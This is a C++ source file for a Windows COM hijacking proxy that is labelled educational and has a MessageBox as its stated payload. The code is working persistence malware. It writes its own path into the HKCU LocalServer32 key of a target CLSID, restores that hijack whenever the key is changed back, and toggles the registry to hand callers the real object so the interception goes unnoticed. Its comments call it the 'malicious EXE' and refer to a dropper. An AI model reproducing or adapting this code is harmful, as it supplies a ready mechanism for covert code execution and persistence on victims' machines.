/*
 * proxy.cpp – Transparent COM LocalServer32 Proxy
 * Educational payload: MessageBox.
 * Reads original server path from HKCU\Software\Classes\CLSID\{guid}\OriginalServer
 * (set by the dropper) or falls back to hardcoded ORIGINAL_SERVER.
 */

#include <windows.h>
#include <combaseapi.h>
#include <string>
#include <cstdio>
#include "config.h"

// ========== Utilities ==========

// This function obtains the full path of the currently executing executable.
// nullptr means: Give me the path of the executable associated with the current process.
std::wstring GetModulePath()
{
    wchar_t buf[MAX_PATH] = {0};
    GetModuleFileNameW(nullptr, buf, _countof(buf));
    return buf;
}

// this function checks if the command line contains -Embedding or /Embedding, which indicates that the process was launched as a COM server.
bool HasEmbeddingFlag()
{
    std::wstring cmdLine = GetCommandLineW();
    for (auto& c : cmdLine) c = towlower(c);
    return (cmdLine.find(L"-embedding") != std::wstring::npos) ||
           (cmdLine.find(L"/embedding") != std::wstring::npos);
}

// This helper reads the default registry value of a specified key.
// example: RegReadDefault(HKEY_CURRENT_USER, L"Software\\Classes\\CLSID\\{...}\\LocalServer32") returns the default value of that key as a std::wstring
std::wstring RegReadDefault(HKEY hRoot, const wchar_t* subKey)
{
    DWORD size = 0;
    // The purpose of this first call is to determine the required buffer size.
    if (RegGetValueW(hRoot, subKey, nullptr, RRF_RT_REG_SZ, nullptr, nullptr, &size) != ERROR_SUCCESS)
        return L"";

    // Allocate a buffer of the appropriate size and read the value.
    std::wstring val(size / sizeof(wchar_t), L'\0');

    // The second call retrieves the actual value into the buffer.
    if (RegGetValueW(hRoot, subKey, nullptr, RRF_RT_REG_SZ, nullptr, &val[0], &size) == ERROR_SUCCESS)
        val.resize((size / sizeof(wchar_t)) - 1);
    else
        val.clear();
    return val;
}

// This helper writes a string value to the default value of a specified registry key.
// example: RegWriteDefault(HKEY_CURRENT_USER, L"Software\\Classes\\CLSID\\{...}\\LocalServer32", L"C:\\Path\\To\\Malware.exe") sets the default value of that key to point to our malicious EXE
bool RegWriteDefault(HKEY hRoot, const wchar_t* subKey, const std::wstring& value)
{
    HKEY hKey;
    // Create or open the specified registry key for writing.
    LONG lRes = RegCreateKeyExW(hRoot, subKey, 0, nullptr, REG_OPTION_NON_VOLATILE,
                                KEY_WRITE, nullptr, &hKey, nullptr);
    // If the key creation/opening failed, return false.
    if (lRes != ERROR_SUCCESS) return false;
    // Set the default value of the key to the specified string.
    lRes = RegSetValueExW(hKey, nullptr, 0, REG_SZ,
                          reinterpret_cast<const BYTE*>(value.c_str()),
                          static_cast<DWORD>((value.length() + 1) * sizeof(wchar_t)));
    // Close the registry key handle and return whether the operation was successful.
    RegCloseKey(hKey);
    return (lRes == ERROR_SUCCESS);
}

// This helper converts a string representation of a CLSID into a CLSID structure.
// example: CLSIDFromStr(L"{...}", clsid) fills the clsid variable with the corresponding CLSID structure.
bool CLSIDFromStr(const wchar_t* str, CLSID& clsid)
{
    return SUCCEEDED(::CLSIDFromString(const_cast<LPOLESTR>(str), &clsid));
}

// Retrieve original server path, first from registry (set by dropper), then fallback.
// This function determines which executable is considered the legitimate/original server.
std::wstring GetOriginalServerPath(const CLSID& clsid)
{
    // 1. Try the dropper's storage in HKCU\Software\Classes\CLSID\<guid>\LocalServer32
    std::wstring orig = RegReadDefault(HKEY_CURRENT_USER, ORIG_SERVER_REG_KEY);
    if (!orig.empty())
        return orig;

    // 2. Fallback to HKLM or HKLM\Software\Classes\CLSID\<guid>\LocalServer32
    wchar_t clsidStr[39];
    StringFromGUID2(clsid, clsidStr, _countof(clsidStr));
    std::wstring subKey = L"Software\\Classes\\CLSID\\";
    subKey += clsidStr;
    subKey += L"\\LocalServer32";
    orig = RegReadDefault(HKEY_LOCAL_MACHINE, subKey.c_str());
    if (!orig.empty())
        return orig;

    // 3. Fallback to HKCR\CLSID\<guid>\LocalServer32
    orig = RegReadDefault(HKEY_CLASSES_ROOT, clsidStr);
    if (!orig.empty())
        return orig;

    // 4. Hardcoded fallback from config.h
    return ORIGINAL_SERVER;
}

// ========== Proxy Class Factory ==========

// This class implements the IClassFactory interface to create instances of the target COM object.
class CProxyFactory : public IClassFactory
{
private:
    volatile LONG   m_refCount;
    CLSID           m_clsid;
    std::wstring    m_originalExe;
    std::wstring    m_malwareExe;
    CRITICAL_SECTION m_cs;
public:
    CProxyFactory(REFCLSID clsid, const std::wstring& orig, const std::wstring& mal)
        : m_refCount(1), m_clsid(clsid), m_originalExe(orig), m_malwareExe(mal)
    {
        InitializeCriticalSection(&m_cs);
    }
    ~CProxyFactory() { DeleteCriticalSection(&m_cs); }

    // IUnknown methods
    // QueryInterface, AddRef, and Release are standard COM methods for managing object lifetimes and interface querying. They allow clients to obtain pointers to supported interfaces and manage reference counts.
    STDMETHODIMP QueryInterface(REFIID riid, void** ppv) override
    {
        if (riid == IID_IUnknown || riid == IID_IClassFactory) {
            *ppv = static_cast<IClassFactory*>(this);
            AddRef();
            return S_OK;
        }
        *ppv = nullptr;
        return E_NOINTERFACE;
    }
    STDMETHODIMP_(ULONG) AddRef() override { return InterlockedIncrement(&m_refCount); }
    STDMETHODIMP_(ULONG) Release() override {
        LONG c = InterlockedDecrement(&m_refCount);
        if (c == 0) delete this;
        return c;
    }

    // IClassFactory methods
    // CreateInstance is called by the COM runtime when a client requests an instance of the COM object. This method temporarily switches the registry to point to the original server, creates the real COM object, and then restores the registry to point back to our malicious EXE. LockServer is not needed for this proxy implementation.
    STDMETHODIMP CreateInstance(IUnknown* pUnkOuter, REFIID riid, void** ppv) override
    {
        if (pUnkOuter) return CLASS_E_NOAGGREGATION;

        wchar_t clsidStr[39];
        StringFromGUID2(m_clsid, clsidStr, _countof(clsidStr));
        std::wstring subKey = L"Software\\Classes\\CLSID\\";
        subKey += clsidStr;
        subKey += L"\\LocalServer32";

        // Critical section ensures that the registry toggle is atomic and thread-safe. Only one thread at a time enters the protected region.
        EnterCriticalSection(&m_cs);
        // 1. Point to original EXE 
        bool ok = RegWriteDefault(HKEY_CURRENT_USER, subKey.c_str(), m_originalExe);
        if (!ok) {
            LeaveCriticalSection(&m_cs);
            return E_FAIL;
        }
        // 2. Create real object

        // create an instance of the object identified by this CLSID and give me the requested interface.
        // CLSCTX_LOCAL_SERVER tells COM to use an out-of-process COM server, typically an executable.
        HRESULT hr = CoCreateInstance(m_clsid, pUnkOuter, CLSCTX_LOCAL_SERVER, riid, ppv);

        // 3. Restore hijack (back to us)
        RegWriteDefault(HKEY_CURRENT_USER, subKey.c_str(), m_malwareExe);
        LeaveCriticalSection(&m_cs);
        return hr;
    }

    STDMETHODIMP LockServer(BOOL) override { return S_OK; }
};

// ========== Entry Point ==========
int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int)
{
    if (!HasEmbeddingFlag()) {
        MessageBoxW(nullptr, L"COM proxy server. Run with -Embedding.", PROXY_FILENAME, MB_OK);
        return 0;
    }

    // ---- PAYLOAD ----
    MessageBoxW(nullptr,
                L"Transparent COM proxy payload executed!\nCalling app will receive the real object.",
                L"COM Hijack – Educational", MB_OK | MB_ICONEXCLAMATION);

    // Parse CLSID
    // The following code snippet retrieves the target CLSID from the configuration and attempts to convert it into a CLSID structure. If the conversion fails, it displays an error message and exits the program.
    CLSID targetClsid;
    if (!CLSIDFromStr(TARGET_CLSID, targetClsid)) {
        MessageBoxW(nullptr, L"Invalid TARGET_CLSID in config.", L"Fatal Error", MB_ICONERROR);
        return 1;
    }

    // Retrieve original server path, first from registry (set by dropper), then fallback to hardcoded.
    std::wstring originalPath = GetOriginalServerPath(targetClsid);
    if (originalPath.empty()) {
        MessageBoxW(nullptr, L"Cannot determine original server path.", L"Fatal Error", MB_ICONERROR);
        return 2;
    }

    // Get our own path (will be written to the hijacked registry key)
    std::wstring malwarePath = GetModulePath();

    // Ensure hijack registry key is correct (self‑heal)
    // This block checks if the registry key for the target CLSID's LocalServer32 points to our malicious executable. If it doesn't, it updates the registry to point to our executable. This ensures that even if the registry was modified or restored, our proxy will still be used for COM activation.
    {
        wchar_t clsidStr[39];
        StringFromGUID2(targetClsid, clsidStr, _countof(clsidStr));
        std::wstring subKey = L"Software\\Classes\\CLSID\\";
        subKey += clsidStr;
        subKey += L"\\LocalServer32";
        std::wstring current = RegReadDefault(HKEY_CURRENT_USER, subKey.c_str());
        if (current != malwarePath)
            RegWriteDefault(HKEY_CURRENT_USER, subKey.c_str(), malwarePath);
    }

    // Initialize COM for multi-threaded apartment, which allows the proxy to handle multiple client requests concurrently.
    HRESULT hr = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        MessageBoxW(nullptr, L"CoInitializeEx failed.", L"Fatal Error", MB_ICONERROR);
        return 3;
    }

    // Create and register the proxy class factory
    CProxyFactory* pFactory = new (std::nothrow) CProxyFactory(targetClsid, originalPath, malwarePath);
    if (!pFactory) {
        CoUninitialize();
        return 4;
    }

    // Register the class factory with COM so that it can create instances of the target CLSID. The REGCLS_MULTIPLEUSE flag allows multiple clients to use the same class factory.
    DWORD dwCookie = 0;
    hr = CoRegisterClassObject(targetClsid, pFactory, CLSCTX_LOCAL_SERVER, REGCLS_MULTIPLEUSE, &dwCookie);
    if (FAILED(hr)) {
        pFactory->Release();
        CoUninitialize();
        MessageBoxW(nullptr, L"CoRegisterClassObject failed.", L"Fatal Error", MB_ICONERROR);
        return 5;
    }

    // Message loop to keep the proxy running and responsive to COM activation requests.
    MSG msg;
    while (GetMessage(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    // Cleanup: Revoke the class factory registration and release resources before exiting.
    CoRevokeClassObject(dwCookie);
    pFactory->Release();
    CoUninitialize();
    return 0;
}